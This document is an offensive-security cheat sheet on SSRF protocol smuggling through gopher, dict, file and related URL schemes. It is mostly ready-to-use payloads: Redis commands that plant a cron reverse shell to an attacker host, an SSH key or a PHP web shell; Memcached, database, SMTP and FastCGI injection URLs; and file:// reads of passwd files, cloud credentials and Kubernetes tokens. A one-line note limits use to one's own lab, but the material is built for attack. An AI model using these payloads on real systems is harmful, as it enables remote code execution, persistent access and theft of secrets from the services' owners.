# Protocol Smuggling (gopher, dict, file, ftp, ldap, tftp)

Changing the URL *scheme* changes what the fetch does. The star is **`gopher://`**: it
lets an SSRF send **arbitrary bytes, including CRLF, to any TCP port**, so you can speak a
victim service's wire protocol and turn a blind HTTP fetch into Redis/FastCGI/DB/SMTP
code execution or injection. Viability depends entirely on the **client** (`01` table):
PHP `curl`/`libcurl` (compiled with the scheme) and Java `URL` are the usual enablers;
`fetch`/headless-Chrome/Go `net/http` are not.

Tooling: generate payloads with **Gopherus** ([tarunkant/Gopherus](https://github.com/tarunkant/Gopherus))
and automate the whole flow with **SSRFmap** (`10`). Chain catalog:
[assetnote/blind-ssrf-chains](https://github.com/assetnote/blind-ssrf-chains).

> Prove protocol-smuggling primitives against **your own** lab/test service. Writing cron
> jobs, SSH keys, or spawning shells on production is destructive — demonstrate the
> primitive, don't detonate it.

---

## How gopher works

`gopher://host:port/_<data>` opens a TCP connection to `host:port` and sends `<data>`
verbatim (the leading char after `/` — here `_` — is the gopher item type and is **not
sent**; use any single char). CRLF must be `%0d%0a`; URL-encode everything. If the URL
passes through the app and *then* a redirect, remember the layers: you may need to
**double-URL-encode** so one layer decodes to the bytes the next layer forwards.

```
gopher://‹host›:‹port›/_‹url-encoded-bytes-of-the-protocol-conversation›
```

⚑ Gopher is **fire-and-forget** for most SSRF sinks: you send bytes but rarely read the
service's reply. Confirm success out-of-band (the side effect: a key appears, a mail
arrives at your OOB mailbox, a callback fires). ⚑ Many modern HTTP clients have dropped
gopher — fingerprint first (try `gopher://‹your-host›:‹port›/_PING%0d%0a` against your own
listener and watch for the bytes).

---

## §Redis (default :6379, often unauth internally) ★

Redis speaks a simple line/RESP protocol over TCP — perfect for gopher. Three classic RCE
primitives via `CONFIG SET dir` + `dbfilename` + `SAVE`:

**1) Write a cron job (Linux, Redis running as root/with cron access):**
Conversation to send (newline-separated; URL-encode as `%0d%0a` between lines):
```
flushall
set x "\n\n*/1 * * * * /bin/bash -c 'bash -i >& /dev/tcp/‹your-host›/‹port› 0>&1'\n\n"
config set dir /var/spool/cron/
config set dbfilename root
save
```
As a gopher URL (schematic — generate the exact encoding with Gopherus):
```
gopher://127.0.0.1:6379/_%2A1%0d%0a%248%0d%0aflushall%0d%0a...%0d%0asave%0d%0a
```

**2) Write an SSH authorized key:**
```
flushall
set x "\n\n‹your-ssh-public-key›\n\n"
config set dir /root/.ssh/
config set dbfilename authorized_keys
save
```
(Elastic ships a detection for this exact pattern —
[Redis CONFIG SET SSH key injection](https://www.elastic.co/guide/en/security/current/potential-redis-config-set-ssh-authorized-key-injection.html).)

**3) Write a web shell** (if a web root is known and writable):
```
config set dir /var/www/html/
config set dbfilename shell.php
set x "<?php system($_GET['c']); ?>"
save
```

**4) RCE via `SLAVEOF` + module load (modern Redis, when `CONFIG` is restricted):** point
the victim Redis as replica of **your** rogue master, serve a malicious module, `MODULE
LOAD` it → RCE (`redis-rogue-server` style). Needs `SLAVEOF`+`MODULE` enabled.
```
slaveof ‹your-host› ‹port›
# (your rogue master feeds a module; then) module load ./exp.so
```

- **Recon first (no write):** `dict://127.0.0.1:6379/INFO`,
  `gopher://127.0.0.1:6379/_INFO%0d%0a` — version, role, whether auth is on.
- ⚑ If `requirepass` is set you need `AUTH ‹pass›` first (sometimes leaked via `INFO`/
  config). ⚑ Some builds restrict `CONFIG SET dir` — fall back to `SLAVEOF`.

## §Memcached (default :11211) 

Text or binary protocol; inject/read cache entries (session fixation, poisoning).
```
dict://127.0.0.1:11211/stats
gopher://127.0.0.1:11211/_stats%0d%0a
gopher://127.0.0.1:11211/_set%20‹key›%200%200%20‹len›%0d%0a‹value›%0d%0a
# via LDAP CRLF carrier: ldap://localhost:11211/%0astats%0aquit
```
Impact: overwrite serialized session objects → auth bypass / deserialization RCE
depending on the app.

## §MySQL (:3306) / PostgreSQL (:5432)

Gopher can send the unauthenticated handshake + a query when the DB trusts localhost (no
password, or `trust` auth). Generate with Gopherus (`mysql`/`postgres` modules); it asks
for username + DB and emits the packet bytes.
```
gopher://127.0.0.1:3306/_‹mysql-handshake+query-bytes›
gopher://127.0.0.1:5432/_‹postgres-startup+query-bytes›
```
Impact: read/modify data as the trusted local user; Postgres `COPY ... TO/FROM PROGRAM`
or `lo_*`/extension tricks can reach RCE; MySQL `INTO OUTFILE` writes files.

## §SMTP (:25/:587) — send mail from the internal relay ★

Speak SMTP line-by-line; send phishing/internal mail or hit an internal-only relay.
```
gopher://127.0.0.1:25/_HELO%20x%0d%0aMAIL%20FROM:<attacker@‹you›>%0d%0aRCPT%20TO:<victim@target>%0d%0aDATA%0d%0aSubject:ssrf%0d%0a%0d%0abody%0d%0a.%0d%0aQUIT%0d%0a
```
Impact: internal spoofed mail, bypass of perimeter mail filtering, sometimes exfil
channel.

## §FastCGI / PHP-FPM (:9000) — PHP RCE ★

If PHP-FPM listens on a TCP port with no auth, craft a FastCGI record that sets
`SCRIPT_FILENAME` to a known PHP file and smuggles `PHP_VALUE` (`auto_prepend_file` =
`php://input`) with your code in the body. Gopherus `fastcgi` module builds the binary
record.
```
gopher://127.0.0.1:9000/_‹binary-FastCGI-record-with-PHP_VALUE+body›
```
Impact: direct **RCE** as the PHP-FPM user. One of the most reliable gopher payoffs.

## §Zabbix (:10051), other line protocols

Zabbix trapper/agent and similar text protocols are smuggle-able; Gopherus and
blind-ssrf-chains cover specific products (Consul, Elasticsearch, etc. are plain HTTP —
use ordinary `http://` SSRF for those).

---

## §`dict://` — service interaction & info leak

Speak one line to a service and read the banner/reply (when the client surfaces it).
```
dict://‹host›:‹port›/                      banner grab
dict://127.0.0.1:6379/INFO                 Redis info
dict://127.0.0.1:11211/stats               Memcached stats
dict://127.0.0.1:25/                        SMTP banner
```
⚑ `dict://` sends `CLIENT ‹word›\r\nQUIT\r\n`-style lines — good for probing/one-liners,
weaker than gopher for multi-command sequences.

## §`file://` — local file read ★

Instant impact where supported (PHP `file_get_contents`, Java `URL`, headless-Chrome
renderers, `libcurl`).
```
file:///etc/passwd              file:///proc/self/environ   (creds/env — ECS/Lambda/k8s)
file:///proc/self/cwd/          file:///proc/self/cmdline
file:///root/.aws/credentials   file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///c:/windows/win.ini      file://\\/\\/etc/passwd     (slash-obfuscation bypass)
file:///etc/hostname            file:///app/.env  /  config files, source, keys
```
If `file://` is blocked, try Java `netdoc:///etc/passwd`, or `jar:file://…!/` for archive
internals.

## §`ftp://`, `tftp://`, `ldap://`

- `ftp://‹user›:‹pass›@127.0.0.1:21/` — reach internal FTP; also OOB connect test
  `ftp://‹your-host›:‹port›/`.
- `tftp://‹your-host›:‹port›/PACKET` — UDP OOB (reach internal TFTP, or confirm blind over
  UDP).
- `ldap://127.0.0.1:389/` — internal LDAP; and as a **CRLF carrier** into text services:
  `ldap://localhost:11211/%0astats%0aquit`.

## §`jar://` / `netdoc://` (Java stacks)

Java's URL handlers enable blind SSRF and file read where other schemes are filtered.
```
jar:http://127.0.0.1!/        jar:https://169.254.169.254!/        netdoc:///etc/passwd
```

---

## Building a gopher payload (recipe)

1. **Fingerprint** the target service (version, auth) via `dict://`/`INFO` or a timing
   scan (`07`).
2. **Write the raw protocol conversation** as plain lines (what you'd type into `nc`).
3. **URL-encode** it: every `\r\n` → `%0d%0a`, spaces → `%20`, `#`/`?`/`%` → encoded.
   Prefix with `gopher://host:port/_`.
4. **Account for decode layers.** If the app URL-decodes once before fetching, your single
   encoding is consumed → **double-encode**. If it passes through a redirect, encode for
   each hop. Test against your own listener to confirm the exact bytes arrive.
5. **Fire, then confirm out-of-band** (gopher is blind): look for the side effect, not a
   reply.
6. Prefer **Gopherus** to generate the tricky binary protocols (FastCGI/MySQL/Postgres)
   and **SSRFmap** to deliver.
